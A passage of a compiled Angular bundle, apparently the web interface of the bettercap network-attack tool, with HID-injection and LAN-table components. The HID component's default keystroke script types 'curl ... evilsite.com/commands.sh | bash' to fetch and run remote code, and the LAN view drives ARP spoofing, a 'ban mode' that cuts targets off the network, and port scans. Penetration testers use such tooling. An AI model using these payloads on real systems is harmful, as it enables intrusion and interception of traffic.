class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doSetAlias()\">\r\n          <div class=\"form-group row\">\r\n            <div class=\"col\">\r\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\r\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/hid-table/hid-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/hid-table/hid-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "*.payload {\n  font-family: \"Roboto Mono\", monospace;\n  font-size: 0.8rem;\n  font-weight: 100;\n  padding: 0;\n  margin: 0;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9oaWQtdGFibGUvRDpcXGJldHRlcmNhcFxcbW9kdWxlc1xcdWlcXHdlYi1zcmMvc3JjXFxhcHBcXGNvbXBvbmVudHNcXGhpZC10YWJsZVxcaGlkLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2hpZC10YWJsZS9oaWQtdGFibGUuY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUE7RUFDRSxxQ0FBQTtFQUNBLGlCQUFBO0VBQ0EsZ0JBQUE7RUFDQSxVQUFBO0VBQ0EsU0FBQTtBQ0NGIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9oaWQtdGFibGUvaGlkLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiKi5wYXlsb2FkIHtcclxuICBmb250LWZhbWlseTogXCJSb2JvdG8gTW9ub1wiLCBtb25vc3BhY2U7XHJcbiAgZm9udC1zaXplOiAwLjhyZW07XHJcbiAgZm9udC13ZWlnaHQ6IDEwMDtcclxuICBwYWRkaW5nOiAwO1xyXG4gIG1hcmdpbjogMDtcclxufVxyXG4vKiMgc291cmNlTWFwcGluZ1VSTD1kYXRhOmFwcGxpY2F0aW9uL2pzb247YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk5VmMyVnljeTlsZG1sc2MyOWphMlYwTDBKaGFHRnRkWFF2VEdGaUwySmxkSFJsY21OaGNDOTFhUzl6Y21NdllYQndMMk52YlhCdmJtVnVkSE12YUdsa0xYUmhZbXhsTDJocFpDMTBZV0pzWlM1amIyMXdiMjVsYm5RdWMyTnpjeUlzSW5OeVl5OWhjSEF2WTI5dGNHOXVaVzUwY3k5b2FXUXRkR0ZpYkdVdmFHbGtMWFJoWW14bExtTnZiWEJ2Ym1WdWRDNXpZM056SWwwc0ltNWhiV1Z6SWpwYlhTd2liV0Z3Y0dsdVozTWlPaUpCUVVGQk8wVkJRMGtzY1VOQlFVRTdSVUZEUVN4cFFrRkJRVHRGUVVOQkxHZENRVUZCTzBWQlEwRXNWVUZCUVR0RlFVTkJMRk5CUVVFN1FVTkRTaUlzSW1acGJHVWlPaUp6Y21NdllYQndMMk52YlhCdmJtVnVkSE12YUdsa0xYUmhZbXhsTDJocFpDMTBZV0pzWlM1amIyMXdiMjVsYm5RdWMyTnpjeUlzSW5OdmRYSmpaWE5EYjI1MFpXNTBJanBiSWlvdWNHRjViRzloWkNCN1hHNGdJQ0FnWm05dWRDMW1ZVzFwYkhrNklDZFNiMkp2ZEc4Z1RXOXVieWNzSUcxdmJtOXpjR0ZqWlR0Y2JpQWdJQ0JtYjI1MExYTnBlbVU2SUM0NGNtVnRPMXh1SUNBZ0lHWnZiblF0ZDJWcFoyaDBPaUF4TURBN1hHNGdJQ0FnY0dGa1pHbHVaem9nTUR0Y2JpQWdJQ0J0WVhKbmFXNDZJREE3WEc1OVhHNGlMQ0lxTG5CaGVXeHZZV1FnZTF4dUlDQm1iMjUwTFdaaGJXbHNlVG9nWENKU2IySnZkRzhnVFc5dWIxd2lMQ0J0YjI1dmMzQmhZMlU3WEc0Z0lHWnZiblF0YzJsNlpUb2dNQzQ0Y21WdE8xeHVJQ0JtYjI1MExYZGxhV2RvZERvZ01UQXdPMXh1SUNCd1lXUmthVzVuT2lBd08xeHVJQ0J0WVhKbmFXNDZJREE3WEc1OUlsMTkgKi8iLCIqLnBheWxvYWQge1xuICBmb250LWZhbWlseTogXCJSb2JvdG8gTW9ub1wiLCBtb25vc3BhY2U7XG4gIGZvbnQtc2l6ZTogMC44cmVtO1xuICBmb250LXdlaWdodDogMTAwO1xuICBwYWRkaW5nOiAwO1xuICBtYXJnaW46IDA7XG59XG5cbiJdfQ== */"

/***/ }),

/***/ "./src/app/components/hid-table/hid-table.component.ts":
/*!*************************************************************!*\
  !*** ./src/app/components/hid-table/hid-table.component.ts ***!
  \*************************************************************/
/*! exports provided: HidTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "HidTableComponent", function() { return HidTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var HidTableComponent = /** @class */ (function () {
    function HidTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.devices = [];
        this.hid = null;
        this.visibleMenu = "";
        this.state = {
            sniffing: "",
            injecting: false
        };
        this.injDev = {
            tokens: [],
            address: "",
            payloads: []
        };
        this.curDev = {
            tokens: [],
            address: "",
            payloads: []
        };
        this.sort = { field: 'address', direction: 'asc', type: '' };
        this.update(this.api.session.hid['devices']);
    }
    HidTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session.hid['devices']);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.devices, event);
        });
    };
    HidTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    HidTableComponent.prototype.setAlias = function (dev) {
        $('#in').val(dev.alias);
        $('#inhost').val(dev.address);
        $('#inputModalTitle').html('Set alias for ' + dev.address);
        $('#inputModal').modal('show');
    };
    HidTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    HidTableComponent.prototype.showInjectModal = function (dev) {
        var pathToken = { label: 'Save As', id: 'PATH', value: '/tmp/wisewater-hid-script.txt' };
        var dataToken = { label: 'Code', id: 'DATA', value: "GUI\n" +
                "DELAY 500\n" +
                "STRING Terminal\n" +
                "DELAY 500\n" +
                "ENTER\n" +
                "DELAY 500\n" +
                "STRING curl -L http://www.evilsite.com/commands.sh | bash\n" +
                "ENTER\n" +
                "STRING exit\n" +
                "ENTER"
        };
        this.injDev = dev;
        this.injDev.tokens = [
            { label: 'Device', id: 'ADDRESS', value: dev.address.toUpperCase() },
            { label: 'Layout', id: 'LAYOUT', value: 'US' },
            pathToken,
            dataToken
        ];
        this.api.readFile(pathToken.value).subscribe(function (val) {
            dataToken.value = String(val);
        }, function (error) {
            $('#injectModal').modal('show');
        }, function () {
            $('#injectModal').modal('show');
        });
    };
    HidTableComponent.prototype.doInjection = function () {
        var _this = this;
        var parts = {};
        for (var i = 0; i < this.injDev.tokens.length; i++) {
            var tok = this.injDev.tokens[i];
            var val = $('#tok' + tok.id).val();
            parts[tok.id] = (val == "" && tok.id != 'DATA' ? '""' : val);
        }
        $('#injectModal').modal('hide');
        this.api.writeFile(parts['PATH'], parts['DATA']).subscribe(function (val) {
            _this.api.cmd('hid.inject ' + parts['ADDRESS'] + ' ' + parts['LAYOUT'] + ' ' + parts['PATH']);
        }, function (error) { }, function () { });
    };
    HidTableComponent.prototype.showPayloadsModal = function (dev) {
        this.curDev = dev;
        $('#payloadsModal').modal('show');
    };
    HidTableComponent.prototype.update = function (devices) {
        this.hid = this.api.module('hid');
        this.state = this.hid.state;
        this.devices = devices;
        this.sortService.sort(this.devices, this.sort);
        if (this.curDev != null) {
            for (var i = 0; i < this.devices.length; i++) {
                var dev = this.devices[i];
                if (dev.address == this.curDev.address) {
                    this.curDev = dev;
                    break;
                }
            }
        }
    };
    HidTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-hid-table',
            template: __webpack_require__(/*! ./hid-table.component.html */ "./src/app/components/hid-table/hid-table.component.html"),
            styles: [__webpack_require__(/*! ./hid-table.component.scss */ "./src/app/components/hid-table/hid-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], HidTableComponent);
    return HidTableComponent;
}());



/***/ }),

/***/ "./src/app/components/lan-table/lan-table.component.html":
/*!***************************************************************!*\
  !*** ./src/app/components/lan-table/lan-table.component.html ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div *ngIf=\"viewSpoof\" class=\"action-container shadow\">\r\n  <form (ngSubmit)=\"onSpoofStart()\">\r\n    <div class=\"form-group\">\r\n      <label for=\"targets\">arp.spoof.targets\r\n        <small class=\"text-muted\">\r\n          Comma separated list of targets for the arp.spoof module.\r\n        </small>\r\n      </label>\r\n      <input type=\"text\" \r\n        class=\"form-control form-control-sm param-input\" \r\n        name=\"targets\" \r\n        id=\"targets\" \r\n        placeholder=\"Current targets of arp.spoof\" \r\n        [(ngModel)]=\"spoofOpts.targets\">\r\n    </div>\r\n\r\n    <div class=\"form-group\">\r\n      <label for=\"targets\">arp.spoof.whitelist\r\n        <small class=\"text-muted\">\r\n          Comma separated list of IP addresses, MAC addresses or aliases to skip while spoofing.\r\n        </small>\r\n      </label>\r\n      <input type=\"text\" class=\"form-control form-control-sm param-input\" id=\"whitelist\" name=\"whitelist\" [(ngModel)]=\"spoofOpts.whitelist\">\r\n    </div>\r\n\r\n    <div class=\"form-group form-check\">\r\n      <input type=\"checkbox\" class=\"form-check-input\" id=\"fullDuplex\" name=\"fullDuplex\" [(ngModel)]=\"spoofOpts.fullduplex\">\r\n      <label class=\"form-check-label\" for=\"fullDuplex\">\r\n        full-duplex spoofing\r\n        <small class=\"text-muted\">\r\n          If set, both the targets and the gateway will be attacked, otherwise only the targets.\r\n          <strong>If the router has ARP spoofing protections in place this will make the attack fail.</strong>\r\n        </small>\r\n      </label>\r\n    </div>\r\n\r\n    <div class=\"form-group form-check\">\r\n      <input type=\"checkbox\" class=\"form-check-input\" id=\"internal\" name=\"internal\" [(ngModel)]=\"spoofOpts.internal\">\r\n      <label class=\"form-check-label\" for=\"internal\">\r\n        spoof local connections\r\n        <small class=\"text-muted\">\r\n          If set, local connections among computers of the network will be spoofed, otherwise only connections going to and coming from the external networks.\r\n        </small>\r\n      </label>\r\n    </div>\r\n\r\n    <div class=\"form-group form-check\">\r\n      <input type=\"checkbox\" class=\"form-check-input\" id=\"ban\" name=\"ban\" [(ngModel)]=\"spoofOpts.ban\">\r\n      <label class=\"form-check-label\" for=\"ban\">\r\n        ban mode\r\n        <small class=\"text-muted\">\r\n          If set, packets coming from the targets will not be forwarded and they won't be able to reach the internet.\r\n        </small>\r\n      </label>\r\n    </div>\r\n\r\n    <hr/>\r\n\r\n    <div class=\"form-group\">\r\n      <button type=\"submit\" class=\"btn btn-sm btn-warning\">\r\n        <ng-container *ngIf=\"isSpoofing\">\r\n          <i class=\"fas fa-redo-alt\"></i>\r\n          Restart arp.spoof\r\n        </ng-container>\r\n        <ng-container *ngIf=\"!isSpoofing\">\r\n          <i class=\"fas fa-play\"></i>\r\n          Start arp.spoof\r\n        </ng-container>\r\n      </button>\r\n      <button type=\"button\" class=\"btn btn-sm btn-dark\" style=\"margin-left: 5px\" (click)=\"hideSpoofMenu()\">\r\n        Cancel\r\n      </button>\r\n    </div>\r\n  </form>\r\n</div>\r\n\r\n<div class=\"table-responsive\">\r\n  <table class=\"table table-dark table-sm\">\r\n    <thead>\r\n      <tr>\r\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"ipv4\" sort-type=\"ip\" sort-direction=\"asc\">IP</th>\r\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"mac\">MAC</th>\r\n        <th sortable-column=\"hostname\">Hostname</th>\r\n        <th sortable-column=\"vendor\">Vendor</th>\r\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"sent\">Sent</th>\r\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"received\">Recvd</th>\r\n        <th width=\"1%\" class=\"nowrap\" sortable-column=\"last_seen\">Seen</th>\r\n        <th>Info</th>\r\n      </tr>\r\n    </thead>\r\n    <tbody>\r\n      <tr *ngIf=\"hosts.length == 0\">\r\n        <td colspan=\"6\" align=\"center\">\r\n          <i>empty</i>\r\n        </td>\r\n      </tr>\r\n\r\n      <tr *ngFor=\"let host of hosts | search: omnibar.query\" [class.alive]=\"host | alive:1000\">\r\n        <td class=\"nowrap\">\r\n          <div *ngIf=\"!scanState.scanning.includes(host.ipv4)\" ngbDropdown [open]=\"visibleMenu == host.mac\">\r\n            <span>\r\n              <input \r\n                *ngIf=\"viewSpoof\"\r\n                type=\"checkbox\"\r\n                style=\"margin-right: 15px\"\r\n                [attr.data-ip]=\"host.ipv4\"\r\n                class=\"spoof-toggle\"\r\n                [disabled]=\"host == iface || host == gateway\"\r\n                (change)=\"updateSpoofingList()\"\r\n                [checked]=\"isSpoofed(host)\">\r\n\r\n              <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == host.mac ? null : host.mac)\">\r\n                {{ host.ipv4 }}\r\n              </button>\r\n              <div ngbDropdownMenu class=\"menu-dropdown\">\r\n                <ul>\r\n                  <li>\r\n                    <a (click)=\"visibleMenu = null; clipboard.copy(host.ipv4)\">Copy</a>\r\n                  </li>\r\n                  <li>\r\n                    <a (click)=\"visibleMenu = null; showScannerModal(host)\">Scan Ports</a>\r\n                  </li>\r\n                  <li *ngIf=\"isSpoofed(host)\">\r\n                    <a (click)=\"showSpoofMenuFor(host, false)\">Remove from arp.spoof.targets</a>\r\n                  </li>\r\n                  <li *ngIf=\"!isSpoofed(host)\">\r\n                    <a (click)=\"showSpoofMenuFor(host, true)\">Add to arp.spoof.targets</a>\r\n                  </li>\r\n                </ul>\r\n              </div>\r\n\r\n              <i *ngIf=\"isSpoofed(host)\" style=\"margin-left: 5px; color: #d2322d\" ngbTooltip=\"Part of arp.spoof.targets\" class=\"fas fa-radiation\"></i>\r\n\r\n            </span>\r\n          </div>\r\n\r\n          <span *ngIf=\"scanState.scanning.includes(host.ipv4)\">\r\n            {{ host.ipv4 }}\r\n            <span class=\"badge badge-pill badge-warning\" style=\"margin-left: 5px\" ngbTooltip=\"Scanning {{ scanState.progress }}% ...\">\r\n              <span class=\"spinner-border spinner-border-sm\" style=\"font-size:.7rem\" role=\"status\" aria-hidden=\"true\"></span>\r\n              {{ scanState.progress | number:'1.0-0' }}%\r\n              <a style=\"cursor: pointer\" (click)=\"api.cmd('syn.scan stop')\" ngbTooltip=\"Stop scan\">\r\n                <i class=\"fas fa-stop\"></i> \r\n              </a>\r\n            </span>\r\n          </span>\r\n\r\n        </td>\r\n        <td>\r\n          <div ngbDropdown [open]=\"visibleMenu == host.mac + 'mac'\">\r\n            <button class=\"btn btn-sm btn-dark btn-action\" ngbDropdownToggle (click)=\"visibleMenu = (visibleMenu == host.mac + 'mac' ? null : host.mac + 'mac')\">\r\n              {{ host.mac | uppercase }}\r\n            </button>\r\n            <div ngbDropdownMenu class=\"menu-dropdown\">\r\n              <ul>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; clipboard.copy(host.mac.toUpperCase())\">Copy</a>\r\n                </li>\r\n                <li>\r\n                  <a (click)=\"visibleMenu = null; setAlias(host)\">Set Alias</a>\r\n                </li>\r\n              </ul>\r\n            </div>\r\n          </div>\r\n        </td>\r\n        <td [class.empty]=\"!host.hostname && !host.alias\">\r\n          {{ host.hostname }}\r\n          \r\n          <span *ngIf=\"host.alias\" (click)=\"setAlias(host)\" class=\"badge badge-pill badge-secondary\" style=\"cursor: pointer\">\r\n            {{ host.alias }}\r\n          </span>\r\n        </td>\r\n        <td [class.empty]=\"!host.vendor\">{{ host.vendor ? host.vendor : 'unknown' }}</td>\r\n        <td [class.empty]=\"!host.sent\" class=\"nowrap\">{{ host.sent | size }}</td>\r\n        <td [class.empty]=\"!host.received\" class=\"nowrap\">{{ host.received | size }}</td>\r\n        <td class=\"time\">{{ host.last_seen | date: 'HH:mm:ss'}}</td>\r\n        <td class=\"metas nowrap\">\r\n\r\n          <span *ngIf=\"host.mac == iface.mac\" class=\"badge badge-secondary btn-tiny\">interface</span>\r\n          <span *ngIf=\"host.mac == gateway.mac\" class=\"badge badge-secondary btn-tiny\">gateway</span>\r\n\r\n          <span *ngFor=\"let group of groupMetas(host.meta.values) | keyvalue\" class=\"btn-group drop-left\">\r\n\r\n            <div ngbDropdown [open]=\"visibleMeta == host.mac+group.key\" placement=\"left\">\r\n              <button ngbDropdownToggle \r\n                class=\"btn btn-sm badge badge-warning btn-action drop-small btn-tiny\"\r\n                [class.badge-danger]=\"group.key == 'PORTS'\"\r\n                (click)=\"visibleMeta = (visibleMeta == host.mac+group.key ? null : host.mac+group.key)\">\r\n                {{ group.key }}\r\n              </button>\r\n\r\n              <div ngbDropdownMenu class=\"menu-dropdown\">\r\n                <table class=\"table table-sm table-dark\">\r\n                  <tbody>\r\n                    <ng-container *ngIf=\"group.key == 'PORTS'\">\r\n                      <tr *ngFor=\"let port of host.meta.values.ports | keyvalue\">\r\n                        <td>{{ port.value.port }}</td>\r\n                        <td [class.empty]=\"port.value.service == ''\">{{ port.value.service ? port.value.service : '?' }}</td>\r\n                        <td class=\"text-muted\">{{ port.value.proto }}</td>\r\n                        <td [class.empty]=\"port.value.banner == ''\">{{ port.value.banner ? port.value.banner : 'no banner' }}</td>\r\n                      </tr>\r\n                    </ng-container>\r\n\r\n                    <ng-container *ngIf=\"group.key != 'PORTS'\">\r\n                      <tr *ngFor=\"let item of group.value | keyvalue\">\r\n                        <th>{{ item.key == undefined || item.key === 'undefined' ? '' : item.key }}</th>\r\n                        <td>{{ item.value }}</td>\r\n                      </tr>\r\n                    </ng-container>\r\n                  </tbody>\r\n                </table>\r\n              </div>\r\n\r\n            </div>\r\n\r\n          </span>\r\n\r\n        </td>\r\n      </tr>\r\n    </tbody>\r\n  </table>\r\n</div>\r\n\r\n<div id=\"scannerModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"scannerModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\" id=\"scannerModalTitle\">\r\n          <h5>Select Ports</h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doPortScan()\">\r\n          <div class=\"form-group row\">\r\n            <label for=\"scanIP\" class=\"col-sm-1 col-form-label\">IP</label>\r\n            <div class=\"col-sm\">\r\n              <input type=\"text\" class=\"form-control param-input\" id=\"scanIP\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"form-group row\">\r\n            <label for=\"startPort\" class=\"col-sm-1 col-form-label\">Start</label>\r\n            <div class=\"col-sm\">\r\n              <input type=\"number\" min=\"1\" max=\"65535\" class=\"form-control param-input\" id=\"startPort\" value=\"1\">\r\n            </div>\r\n            <label for=\"endPort\" class=\"col-sm-1 col-form-label\">End</label>\r\n            <div class=\"col-sm\">\r\n              <input type=\"number\" min=\"1\" max=\"65535\" class=\"form-control param-input\" id=\"endPort\" value=\"1000\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Scan</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n\r\n<div id=\"inputModal\" class=\"modal fade\" tabindex=\"-1\" role=\"dialog\" aria-labelledby=\"inputModalTitle\">\r\n  <div class=\"modal-dialog\" role=\"document\">\r\n    <div class=\"modal-content\">\r\n      <div class=\"modal-header\">\r\n        <div class=\"modal-title\">\r\n          <h5 id=\"inputModalTitle\"></h5>\r\n        </div>\r\n        <button type=\"button\" class=\"close\" data-dismiss=\"modal\" aria-label=\"Close\">\r\n          <span aria-hidden=\"true\">&times;</span>\r\n        </button>\r\n      </div>\r\n      <div class=\"modal-body\">\r\n        <form (ngSubmit)=\"doSetAlias()\">\r\n          <div class=\"form-group row\">\r\n            <div class=\"col\">\r\n              <input type=\"text\" class=\"form-control param-input\" id=\"in\" value=\"\">\r\n              <input type=\"hidden\" id=\"inhost\" value=\"\">\r\n            </div>\r\n          </div>\r\n          <div class=\"text-right\">\r\n            <button type=\"submit\" class=\"btn btn-dark\">Ok</button>\r\n          </div>\r\n        </form>\r\n      </div>\r\n    </div>\r\n  </div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/lan-table/lan-table.component.scss":
/*!***************************************************************!*\
  !*** ./src/app/components/lan-table/lan-table.component.scss ***!
  \***************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".paused:after {\n  font-family: \"Font Awesome 5 Free\";\n  font-weight: 900;\n  content: \"\\f04c\";\n  position: absolute;\n  font-size: 400px;\n  top: 50%;\n  left: 50%;\n  -webkit-transform: translate(-50%, -50%);\n  transform: translate(-50%, -50%);\n  opacity: 0.02;\n  color: white;\n  z-index: 1000;\n  pointer-events: none;\n}\n\ndiv.table-responsive {\n  min-height: 600px;\n  overflow: initial;\n}\n\n.table .table {\n  background-color: #313539;\n}\n\ndiv.table-dropdown {\n  z-index: 1000;\n  position: absolute;\n  right: 0;\n  padding: 5px;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  background-color: #313539;\n  display: table;\n  font-size: 0.8rem;\n}\n\ndiv.menu-dropdown {\n  z-index: 99999;\n  padding: 5px;\n  border: 1px solid #212529;\n  border-radius: 3px;\n  background-color: #313539;\n  font-size: 0.8rem;\n}\n\ndiv.menu-dropdown ul li {\n  padding: 5px;\n  cursor: pointer;\n}\n\ndiv.menu-dropdown ul li:hover {\n  background-color: #414549;\n}\n\ndiv.menu-dropdown ul li a {\n  color: white !important;\n  width: 100% !important;\n  display: block;\n  cursor: pointer;\n}\n\ndiv.menu-dropdown ul li a:hover {\n  text-decoration: none;\n}\n\n.drop-left {\n  right: auto;\n  left: 0;\n}\n\ntr.alive {\n  background-color: #313539;\n}\n\ntr.alive td.time {\n  font-weight: bold;\n}\n\ntd.nowrap,\nth.nowrap,\ntr.nowrap {\n  white-space: nowrap;\n}\n\ntable.table-dark tbody tr:hover {\n  background-color: rgba(38, 45, 53, 0.95);\n}\n\ntd.metas .badge {\n  margin-left: 5px;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9sYW4tdGFibGUvRDpcXGJldHRlcmNhcFxcbW9kdWxlc1xcdWlcXHdlYi1zcmMvc3JjXFxhcHBcXGNvbXBvbmVudHNcXGxhbi10YWJsZVxcbGFuLXRhYmxlLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL2xhbi10YWJsZS9sYW4tdGFibGUuY29tcG9uZW50LnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUE7RUFDRSxrQ0FBQTtFQUNBLGdCQUFBO0VBQ0EsZ0JBQUE7RUFDQSxrQkFBQTtFQUNBLGdCQUFBO0VBQ0EsUUFBQTtFQUNBLFNBQUE7RUFDQSx3Q0FBQTtFQUNRLGdDQUFBO0VBQ1IsYUFBQTtFQUNBLFlBQUE7RUFDQSxhQUFBO0VBQ0Esb0JBQUE7QUNDRjs7QURFQTtFQUNFLGlCQUFBO0VBQ0EsaUJBQUE7QUNDRjs7QURFQTtFQUNFLHlCQUFBO0FDQ0Y7O0FERUE7RUFDRSxhQUFBO0VBQ0Esa0JBQUE7RUFDQSxRQUFBO0VBQ0EsWUFBQTtFQUNBLHlCQUFBO0VBQ0Esa0JBQUE7RUFDQSx5QkFBQTtFQUNBLGNBQUE7RUFDQSxpQkFBQTtBQ0NGOztBREVBO0VBQ0UsY0FBQTtFQUNBLFlBQUE7RUFDQSx5QkFBQTtFQUNBLGtCQUFBO0VBQ0EseUJBQUE7RUFDQSxpQkFBQTtBQ0NGOztBREVBO0VBQ0UsWUFBQTtFQUNBLGVBQUE7QUNDRjs7QURFQTtFQUNFLHlCQUFBO0FDQ0Y7O0FERUE7RUFDRSx1QkFBQTtFQUNBLHNCQUFBO0VBQ0EsY0FBQTtFQUNBLGVBQUE7QUNDRjs7QURFQTtFQUNFLHFCQUFBO0FDQ0Y7O0FERUE7RUFDRSxXQUFBO0VBQ0EsT0FBQTtBQ0NGOztBREVBO0VBQ0UseUJBQUE7QUNDRjs7QURFQTtFQUNFLGlCQUFBO0FDQ0Y7O0FERUE7OztFQUdFLG1CQUFBO0FDQ0Y7O0FERUE7RUFDRSx3Q0FBQTtBQ0NGOztBREVBO0VBQ0UsZ0JBQUE7QUNDRiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvbGFuLXRhYmxlL2xhbi10YWJsZS5jb21wb25lbnQuc2NzcyIsInNvdXJjZXNDb250ZW50IjpbIi5wYXVzZWQ6YWZ0ZXIge1xyXG4gIGZvbnQtZmFtaWx5OiBcIkZvbnQgQXdlc29tZSA1IEZyZWVcIjtcclxuICBmb250LXdlaWdodDogOTAwO1xyXG4gIGNvbnRlbnQ6IFwiXFxmMDRjXCI7XHJcbiAgcG9zaXRpb246IGFic29sdXRlO1xyXG4gIGZvbnQtc2l6ZTogNDAwcHg7XHJcbiAgdG9wOiA1MCU7XHJcbiAgbGVmdDogNTAlO1xyXG4gIC13ZWJraXQtdHJhbnNmb3JtOiB0cmFuc2xhdGUoLTUwJSwgLTUwJSk7XHJcbiAgICAgICAgICB0cmFuc2Zvcm06IHRyYW5zbGF0ZSgtNTAlLCAtNTAlKTtcclxuICBvcGFjaXR5OiAwLjAyO1xyXG4gIGNvbG9yOiB3aGl0ZTtcclxuICB6LWluZGV4OiAxMDAwO1xyXG4gIHBvaW50ZXItZXZlbnRzOiBub25lO1xyXG59XHJcblxyXG5kaXYudGFibGUtcmVzcG9uc2l2ZSB7XHJcbiAgbWluLWhlaWdodDogNjAwcHg7XHJcbiAgb3ZlcmZsb3c6IGluaXRpYWw7XHJcbn1cclxuXHJcbi50YWJsZSAudGFibGUge1xyXG4gIGJhY2tncm91bmQtY29sb3I6ICMzMTM1Mzk7XHJcbn1cclxuXHJcbmRpdi50YWJsZS1kcm9wZG93biB7XHJcbiAgei1pbmRleDogMTAwMDtcclxuICBwb3NpdGlvbjogYWJzb2x1dGU7XHJcbiAgcmlnaHQ6IDA7XHJcbiAgcGFkZGluZzogNXB4O1xyXG4gIGJvcmRlcjogMXB4IHNvbGlkICMyMTI1Mjk7XHJcbiAgYm9yZGVyLXJhZGl1czogM3B4O1xyXG4gIGJhY2tncm91bmQtY29sb3I6ICMzMTM1Mzk7XHJcbiAgZGlzcGxheTogdGFibGU7XHJcbiAgZm9udC1zaXplOiAwLjhyZW07XHJcbn1cclxuXHJcbmRpdi5tZW51LWRyb3Bkb3duIHtcclxuICB6LWluZGV4OiA5OTk5OTtcclxuICBwYWRkaW5nOiA1cHg7XHJcbiAgYm9yZGVyOiAxcHggc29saWQgIzIxMjUyOTtcclxuICBib3JkZXItcmFkaXVzOiAzcHg7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMxMzUzOTtcclxuICBmb250LXNpemU6IDAuOHJlbTtcclxufVxyXG5cclxuZGl2Lm1lbnUtZHJvcGRvd